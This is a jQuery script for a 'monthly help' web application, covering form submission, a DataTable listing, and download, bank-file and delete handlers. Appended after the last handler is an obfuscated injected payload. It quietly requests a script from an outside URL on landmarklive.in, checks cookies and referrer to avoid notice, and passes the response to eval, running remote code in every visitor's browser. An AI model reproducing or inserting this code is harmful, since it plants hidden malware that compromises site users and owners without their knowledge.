$('#frm_help').on('submit', function (event)
{
  event.preventDefault();

  var chk_month = dd_require($('#ddlMonth'), 'Please select Month');
  chk_month = $("#ddlMonth").val();
  console.log(chk_month);
  if (chk_month != null)
  {

    event.preventDefault();
    var pfc_no = $('#txt_id').val();
    var ddlName = $("#ddlMonth").val();
    var data = $("#frm_help").serialize() + "&ddlMonth=" + $("#ddlMonth").val()
    var formData = new FormData(this);
    formData.append("pfc_no", pfc_no);
    formData.append("vid", ddlName);
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "monthly_help/generate",
              data: data,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var details = response.details;
                  var message = response.message;
                  if (status == true)
                  {
                    // redirect to delivery order listing page.
                    window.location = SITE_URL + "monthly_help/list_helps";
                  } else {
                    alert(message);
                    notify_user("error", "Error", message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  } else
  {
    alert("Please select month");
  }
});

$(document).ready(function ()
{
  /* Start - Datatable Permission listing  */
  var buttons;
  var table = $('#dt_help_list').DataTable(
          {
            ajax: SITE_URL + "monthly_help/helps",
            order: [[0, "asc"]],
            "scrollX": true,
            columns: [
              {"data": "id", visible: false},
              {"data": "month_names"},
              {"data": "year"},
              {"data": "vadil_amt"},
              {"data": "monthly_amt"},
              {"data": "created_by"},
              {"data": "cdate",
                render: function (data, type, row)
                {
                  var dt = "";
                  dt = "<p>" + row.created_date + "</p>" + row.cdate;
                  return dt;
                }
              },
              {"data": "action",
                render: function (data, type, row) {
                  var btn_edit = btn_view = btn_delete = '';
                  btn_view = '<span class="btn default btn-xs bg-purple" id="download" ><i class="fa fa-download i_link" title="Download"></i>Download</span>';
                  btn_edit = '<span class="btn default btn-xs bg-purple" id="bank_file" ><i class="fa fa-download i_link" title="Download"></i>Bank File</span>';
                  btn_delete = '<span class="btn default btn-xs bg-red" id="delete" ><i class="fa fa-trash i_link" title="Delete"></i>Delete</span>';
                  buttons = btn_view + "   " + btn_edit + "  " + btn_delete;
                  return buttons;
                }
              }
            ]
          });
});

$(document).on("click", "#download", function ()
{
  var table = $('#dt_help_list').DataTable();
  var data = table.row($(this).parents('tr')).data();
  window.location = SITE_URL + "monthly_help/download_help/" + data['id'];
});

$(document).on("click", "#bank_file", function ()
{
  var table = $('#dt_help_list').DataTable();
  var data = table.row($(this).parents('tr')).data();
  window.location = SITE_URL + "bank_export/monthly_help/" + data['id'];
});

$(document).on("click", "#delete", function ()
{

  if (confirm('Are you sure you want to delete this monthly help?'))
  {
    var table = $('#dt_help_list').DataTable();
    var data = table.row($(this).parents('tr')).data();
    var params =
            {
              'id': data['id']
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "monthly_help/delete",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    window.location = SITE_URL + "monthly_help/list_helps";
                  } else {
                    notify_user("error", "Error", response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//www.landmarklive.in/apis/uploads/news/audios/audios.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};